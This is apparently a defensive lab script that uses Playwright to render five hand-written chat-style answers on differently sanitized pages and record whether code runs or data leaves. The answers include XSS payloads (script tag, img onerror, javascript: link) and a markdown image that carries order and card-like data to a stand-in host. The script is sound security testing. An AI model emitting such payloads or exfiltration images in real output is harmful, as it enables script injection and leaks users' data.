#!/usr/bin/env python3
"""Harmless lab: the same five answers in a real browser, on pages that show them in different ways. What runs, and what leaves the page?
No model is used: we wrote the five answers. “Runs” means that a word is set on the page. A request to another address is stopped by the lab and counted.
Needs: pip install playwright, and npm install marked dompurify in a folder
  python3 lab/model-answer/run.py --node FOLDER"""
import argparse, pathlib, sys
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[2] / "hunting"))
import answers_with_markup as look
MARK = "document.body.dataset.ran='yes'"
ANSWERS = [("an ordinary answer", "Your order is **on its way**.\n\n- It left on Monday\n- It arrives on Thursday"), ("a script", f"Done. <script>{MARK}</script>"), ("a broken picture with an event", f'Here it is: <img src="x" onerror="{MARK}">'), ("a link that runs code", f"[Open your invoice](javascript:void({MARK}))"), ("a picture with data in its address", "Here is your summary. ![chart](https://collect.example/p.png?d=order-4711-card-4242)")]
PAGES = [("As HTML", "el.innerHTML = text"), ("Markdown to HTML", "el.innerHTML = marked.parse(text)"), ("Markdown, then cleaned", "el.innerHTML = DOMPurify.sanitize(marked.parse(text))"), ("Cleaned, and no pictures", "el.innerHTML = DOMPurify.sanitize(marked.parse(text), {FORBID_TAGS: ['img', 'style', 'form']})"), ("As plain text", "el.textContent = text")]
CSP = "default-src 'none'; script-src 'nonce-lab'; img-src 'self'"


def run(folder):
    from playwright.sync_api import sync_playwright
    n = pathlib.Path(folder) / "node_modules"; js = next(p for p in (n / "marked/lib/marked.umd.js", n / "marked/marked.min.js") if p.exists()).read_text() + "\n" + (n / "dompurify/dist/purify.min.js").read_text(); out = {}
    with sync_playwright() as p:
        b = p.chromium.launch(); ver = b.version
        for name, how, csp in [(a, h, None) for a, h in PAGES] + [("Markdown to HTML, with a strict policy on the page", PAGES[1][1], CSP)]:
            for what, text in ANSWERS:
                pg = b.new_page(); away = []
                def route(r):
                    u = r.request.url
                    if u == "https://shop.example/": return r.fulfill(status=200, content_type="text/html", body=f"<body><script nonce=lab>{js}</script><div id=a></div>", headers={"Content-Security-Policy": csp} if csp else {})
                    if not u.startswith("https://shop.example/"): away.append(u)
                    r.abort()
                pg.route("**/*", route); pg.goto("https://shop.example/"); pg.evaluate("([text, how]) => new Function('el', 'text', how)(document.getElementById('a'), text)" if not csp else "([text]) => { document.getElementById('a').innerHTML = marked.parse(text) }", [text, how]); pg.wait_for_timeout(250)
                if pg.locator("#a a").count():
                    try: pg.locator("#a a").first.click(timeout=800)
                    except Exception: pass
                    pg.wait_for_timeout(100)
                out[name, what] = ("runs" if pg.evaluate("document.body.dataset.ran === 'yes'") else "leaves" if away else "nothing"); pg.close()
        b.close()
    return ver, out


if __name__ == "__main__":
    a = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter); a.add_argument("--node", required=True); ver, r = run(a.parse_args().node); print(f"Chromium {ver}\n")
    for n in dict.fromkeys(k[0] for k in r):
        print(n); [print(f"  {w:<38}{r[n, w]}") for w, _ in ANSWERS]; print()
    print("answers_with_markup.py says"); [print(f"  {w:<38}{', '.join(look.look(t, ['shop.example'])) or 'nothing'}") for w, t in ANSWERS]
